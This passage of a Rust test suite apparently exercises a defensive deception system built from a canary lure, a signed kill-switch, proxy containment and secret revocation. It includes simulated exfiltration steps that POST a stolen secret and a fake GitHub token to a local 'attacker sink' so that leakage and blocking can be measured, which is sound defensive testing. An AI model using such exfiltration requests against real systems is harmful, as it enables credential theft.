    )
    .await?;

    // Negative Control A: Benign visit + wrong-token canary_mismatch MUST trigger 0 kill-switches
    let _ = http_call(lure_addr, Method::GET, "/", None, None, b"").await?;
    let _ = http_call(
        lure_addr,
        Method::GET,
        &format!("{canary_path}?token=WRONG_TOKEN_NEG_CONTROL"),
        None,
        None,
        b"",
    )
    .await?;
    tokio::time::sleep(Duration::from_millis(80)).await;

    let mut bridge = LureCanaryBridge::new(canary_path, "owner-root-ed25519");
    let mut benign_and_mismatch_false_triggers = 0u64;
    if let Ok(raw_pre) = fs::read_to_string(&lure_log_path) {
        for line in raw_pre.lines() {
            if bridge
                .evaluate_jsonl_line(
                    line,
                    &owner_kp,
                    &fabric,
                    target_session,
                    target_workload,
                    now_ms(),
                )?
                .is_some()
            {
                benign_and_mismatch_false_triggers += 1;
            }
        }
    }
    let mismatch_rejected_count = bridge.false_trigger_rejections();

    // Negative Control B: Forged Kill-Switch rejected fail-closed with 0 hooks fired
    let mut forged_ks = KillSwitchEvent::sign(
        &owner_kp,
        "ks-lv13-forged",
        target_session,
        target_workload,
        "veil-lure-canary",
        "forged",
        now_ms(),
        "owner-root-ed25519",
    );
    forged_ks.reason = "tampered".to_string();
    let forged_killswitch_rejected = fabric.trigger_kill_switch(&forged_ks).is_err()
        && !tell_hook_fired.load(Ordering::SeqCst)
        && !warden_hook_fired.load(Ordering::SeqCst);

    // 3. ATTACKER FOLLOWS CANARY URL -> Bounded Stall + Zero-Value Decoy + Hook-Wired Containment
    let (formal_clamped_stall, _) =
        formal_deception_bounded_response(configured_stall_ms, configured_max_stall_ms, 0x01);
    let effective_max_stall_ms = configured_max_stall_ms.min(FORMAL_DECEPTION_MAX_STALL_MS);
    let stall_upper_bound_ms = effective_max_stall_ms
        .saturating_add(stall_scheduling_tolerance_ms)
        .min(FORMAL_DECEPTION_MAX_STALL_MS);
    let canary_timeout = Duration::from_millis(
        stall_upper_bound_ms
            .saturating_add(1_000)
            .min(FORMAL_DECEPTION_MAX_STALL_MS),
    );
    let t0 = Instant::now();
    let canary_call = tokio::time::timeout(
        canary_timeout,
        http_call(
            lure_addr,
            Method::GET,
            &format!("{canary_path}?token={canary_token}"),
            None,
            None,
            b"",
        ),
    )
    .await;
    let attacker_stall_ms = t0.elapsed().as_millis() as u64;
    let (canary_completed_in_time, decoy_body) = match canary_call {
        Ok(Ok((_lure_status, body))) => (true, body),
        Ok(Err(e)) => return Err(e),
        Err(_) => (false, String::new()),
    };
    let decoy_response_contains_real_secret = decoy_body.contains(real_secret);

    let attacker_stall_bounded = canary_completed_in_time
        && attacker_stall_ms >= formal_clamped_stall.saturating_sub(40)
        && attacker_stall_ms <= stall_upper_bound_ms;

    // Wait briefly for veil-lure JSONL flush, then feed to LureCanaryBridge -> fires live hooks!
    let mut ks_receipt: Option<KillSwitchReceipt> = None;
    for _ in 0..20 {
        if let Ok(raw) = fs::read_to_string(&lure_log_path) {
            for line in raw.lines() {
                if let Some(rec) = bridge.evaluate_jsonl_line(
                    line,
                    &owner_kp,
                    &fabric,
                    target_session,
                    target_workload,
                    now_ms(),
                )? {
                    ks_receipt = Some(rec);
                    break;
                }
            }
        }
        if ks_receipt.is_some() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }

    let canary_followed_detected = ks_receipt.is_some();

    // Post-trigger checks on RUNNING veil-proxy gateway
    let (proxy_post_trigger_status, _) = http_call(
        gw.addr,
        Method::POST,
        "/api/ok",
        Some(target_session),
        None,
        br#"{"message":"attacker retry after canary"}"#,
    )
    .await?;
    let (proxy_exfil_post_trigger_status, _) = http_call(
        gw.addr,
        Method::POST,
        "/api/exfil",
        Some(target_session),
        None,
        format!("{{\"stolen\":\"{real_secret}\"}}").as_bytes(),
    )
    .await?;

    let tell_cow_host_unchanged = tell_cow_verified.load(Ordering::SeqCst);
    let inproc_amnesia_revoked = am_slot
        .lock()
        .map_err(|_| anyhow!("lock poisoned"))?
        .read_file("ephemeral.txt")
        .is_err();
    let amnesia_key_revoked_zero_plaintext =
        inproc_amnesia_revoked && live_amnesia_verified.load(Ordering::SeqCst);

    // Teardown live servers
    drop(lure_child_guard);
    if let Some(stop) = inproc_lure_stop {
        let _ = stop.send(());
    }
    gw.shutdown().await;
    let _ = authorized_stop.send(());
    let _ = after_sink_stop.send(());

    let after_real_secret_leaked_bytes = after_leaked_counter.load(Ordering::SeqCst);
    let attacker_sink_exfil_attempts_observed = after_sink_reqs.load(Ordering::SeqCst);
    let authorized_upstream_received_broker_secret = authorized_saw_secret.load(Ordering::SeqCst);
    let mountinfo_user_fuse_after = count_user_fuse_mounts();
    let staging_residuals = fs::read_dir(&protected_ws)?
        .filter_map(|e| e.ok())
        .filter(|e| e.file_name() != ".env" && e.file_name() != "source.txt")
        .count();

    let (formal_conv, formal_leaked) = formal_deception_canary_trigger(
        canary_followed_detected,
        canary_followed_detected,
        true,
        true,
        tell_hook_fired.load(Ordering::SeqCst) && tell_cow_host_unchanged,
        warden_hook_fired.load(Ordering::SeqCst),
        amnesia_key_revoked_zero_plaintext,
        after_workspace_real_secret_bytes > 0,
        real_secret.len() as u32,
    );
    let killswitch_bus_dispatched_all_4_hooks = ks_receipt
        .as_ref()
        .map(|r| r.all_layers_converged)
        .unwrap_or(false)
        && formal_conv
        && formal_leaked == 0
        && proxy_post_trigger_status == 403;

    let proxy_containment_mode = "live_enforced".to_string();
    let tell_containment_mode = if used_live_tell_binary && tell_cow_host_unchanged {
        "live_enforced".to_string()
    } else {
        "simulated_hook".to_string()
    };
    let amnesia_containment_mode =
        if used_live_amnesia_binary && live_amnesia_verified.load(Ordering::SeqCst) {
            "live_enforced".to_string()
        } else {
            "inproc_amnesia_only".to_string()
        };
    let warden_containment_mode = "simulated_hook_no_root_bpf".to_string();

    let live_enforced_layer_count: u8 = 1
        + u8::from(tell_containment_mode == "live_enforced")
        + u8::from(amnesia_containment_mode == "live_enforced");
    let simulated_layer_count: u8 = 4 - live_enforced_layer_count;
    let four_layer_live_enforced = live_enforced_layer_count == 4;

    let all_passed = before_real_secret_leaked_bytes > 0
        && after_workspace_real_secret_bytes == 0
        && after_real_secret_leaked_bytes == 0
        && attacker_sink_exfil_attempts_observed >= 1
        && authorized_upstream_received_broker_secret
        && !decoy_response_contains_real_secret
        && attacker_stall_bounded
        && benign_and_mismatch_false_triggers == 0
        && mismatch_rejected_count >= 1
        && canary_followed_detected
        && forged_killswitch_rejected
        && proxy_pre_trigger_status == 200
        && proxy_post_trigger_status == 403
        && proxy_exfil_post_trigger_status == 403
        && killswitch_bus_dispatched_all_4_hooks
        && tell_cow_host_unchanged
        && amnesia_key_revoked_zero_plaintext
        && mountinfo_user_fuse_before == mountinfo_user_fuse_after
        && staging_residuals == 0;

    Ok(Lv13DeceptionReport {
        schema_version: "lv13-active-deception-closed-loop-v2".to_string(),
        os: std::env::consts::OS.to_string(),
        arch: std::env::consts::ARCH.to_string(),
        used_live_lure_binary,
        used_live_tell_binary,
        used_live_amnesia_binary,
        proxy_containment_mode,
        tell_containment_mode,
        amnesia_containment_mode,
        warden_containment_mode,
        live_enforced_layer_count,
        simulated_layer_count,
        before_real_secret_leaked_bytes,
        after_workspace_real_secret_bytes,
        after_real_secret_leaked_bytes,
        attacker_sink_exfil_attempts_observed,
        authorized_upstream_received_broker_secret,
        decoy_response_contains_real_secret,
        configured_max_stall_ms,
        stall_scheduling_tolerance_ms,
        attacker_stall_ms,
        attacker_stall_bounded,
        benign_and_mismatch_false_triggers,
        mismatch_rejected_count,
        canary_followed_detected,
        forged_killswitch_rejected,
        proxy_pre_trigger_status,
        proxy_post_trigger_status,
        proxy_exfil_post_trigger_status,
        killswitch_bus_dispatched_all_4_hooks,
        four_layer_live_enforced,
        tell_cow_host_unchanged,
        amnesia_key_revoked_zero_plaintext,
        mountinfo_user_fuse_before,
        mountinfo_user_fuse_after,
        staging_residuals,
        all_passed,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[tokio::test]
    async fn lv13_active_deception_closed_loop_passes_and_blocks_false_triggers() {
        let dir = tempfile::tempdir().unwrap();
        let rep = run_lv13_deception_suite(&Lv13DeceptionOptions {
            work_dir: dir.path().to_path_buf(),
            lure_bin: None,
            tell_bin: None,
            amnesia_bin: None,
        })
        .await
        .unwrap();
        assert!(rep.all_passed, "{rep:#?}");
        assert!(rep.before_real_secret_leaked_bytes > 0);
        assert_eq!(rep.after_real_secret_leaked_bytes, 0);
        assert!(rep.attacker_sink_exfil_attempts_observed >= 1);
        assert!(rep.authorized_upstream_received_broker_secret);
        assert_eq!(rep.benign_and_mismatch_false_triggers, 0);
        assert_eq!(rep.proxy_post_trigger_status, 403);
        assert_eq!(rep.live_enforced_layer_count, 1);
        assert!(!rep.four_layer_live_enforced);
    }

    #[tokio::test]
    async fn attacker_sink_counts_secret_in_authorization_header() {
        let secret = "ghp_HeaderLeakRegressionGuard0123456789";
        let (addr, leaked, reqs, stop) = spawn_attacker_sink(secret.to_string()).await.unwrap();
        let _ = http_call(
            addr,
            Method::POST,
            "/exfil",
            None,
            Some(&format!("Bearer {secret}")),
            b"{\"body\":\"clean\"}",
        )
        .await
        .unwrap();
        let _ = stop.send(());
        assert_eq!(reqs.load(Ordering::SeqCst), 1);
        assert!(leaked.load(Ordering::SeqCst) >= secret.len() as u64);
    }
}
